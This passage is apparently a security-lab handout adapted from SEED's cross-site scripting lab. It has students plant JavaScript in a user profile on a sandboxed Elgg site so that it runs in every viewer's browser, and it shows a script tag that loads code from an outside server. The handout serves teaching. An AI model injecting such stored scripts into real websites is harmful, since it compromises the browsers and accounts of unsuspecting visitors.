Elgg shows a profile to its viewers without encoding it, so JavaScript in Samy's profile runs in the browser of each user who views it. Here it opens an alert window: JavaScript's `alert()` function does that. Log in as `samy` (password `seedsamy`) and put your script in Samy's profile, in the brief description field for example.

This script is short enough for the brief description field. A longer one may not fit in the form. Put that one in a file of its own, with the `.js` extension, and load it with the `src` attribute of the `<script>` tag:

```html
<script type="text/javascript"
        src="http://www.example.com/myscripts.js">
</script>
```

The page then fetches the script from `http://www.example.com`, which can be any web server.

> **Note:** The machine has no Internet, so there is no `www.example.com`. To serve a file of your own, put it in `/var/www/csp` with `sudo`: `http://www.example60.com/` and `http://www.example70.com/` serve that folder (they are the CSP sites of Task 7).

> **Differs from SEED:** SEED's handout shows the JavaScript program for this task; WebSeed leaves the code out.

> **Check:** the Check logs in as Alice in a hidden tab of your Firefox and opens Samy's profile. It passes when an alert window opens in that tab.
